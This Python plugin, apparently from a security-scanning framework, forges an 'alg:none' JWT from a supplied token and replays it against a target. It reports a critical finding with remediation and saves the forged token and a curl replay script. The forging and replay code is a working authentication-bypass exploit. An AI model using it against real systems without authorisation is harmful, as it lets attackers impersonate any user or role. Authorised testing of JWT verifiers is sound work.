"""Replay an accepted JWT with alg:none."""

from __future__ import annotations

import base64
import json

from core.poc_api import PocContext, PocPlugin, Status
from core.plugin_api import Severity
from core.poc_util import similarity


def b64(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")


class JwtNone(PocPlugin):
    id = "poc.jwt"
    name = "JWT alg:none"
    description = "Rewrites the supplied JWT to alg:none and replays it."
    version = "1.0.0"
    order = 100
    needs = ("auth",)

    def run(self, ctx: PocContext) -> None:
        token = (ctx.config.get("jwt") or "").strip()
        if not token:
            return
        parts = token.split(".")
        if len(parts) != 3:
            ctx.log("supplied JWT does not have three segments")
            return
        try:
            header = json.loads(base64.urlsafe_b64decode(parts[0] + "=="))
            claims = json.loads(base64.urlsafe_b64decode(parts[1] + "=="))
        except Exception:
            ctx.log("supplied JWT payload is not decodable")
            return

        baseline = ctx.get(ctx.target)
        if baseline is None:
            return
        for alg in ("none", "None", "NONE"):
            header.update({"alg": alg})
            header.pop("kid", None)
            forged = f"{b64(json.dumps(header).encode())}.{b64(json.dumps(claims).encode())}."
            res = ctx.get(ctx.target, headers={"Authorization": f"Bearer {forged}"})
            if res is None or res.status >= 400:
                continue
            if similarity(res.text, baseline.text) >= 0.90:
                ctx.emit(
                    title="JWT accepted with alg:none",
                    severity=Severity.CRITICAL, status=Status.CONFIRMED,
                    confidence="medium", category="poc.jwt", url=ctx.target,
                    evidence=ctx.evidence_block(res, res),
                    description=f"A token with alg={alg} and no signature is accepted "
                                "and yields a normal authenticated response.",
                    impact="Forge any identity or role without knowing the secret.",
                    remediation="Reject 'none' in the verifier and pin the expected algorithm.",
                    cwe="CWE-347", owasp="A02:2021", tags=["jwt", "auth"],
                    artifacts=[ctx.artifact("forged.jwt", forged + "\n"),
                               ctx.artifact("replay.sh",
                                            ctx.curl("GET", ctx.target,
                                                     {"Authorization": f"Bearer {forged}"}) + "\n",
                                            True)])
                return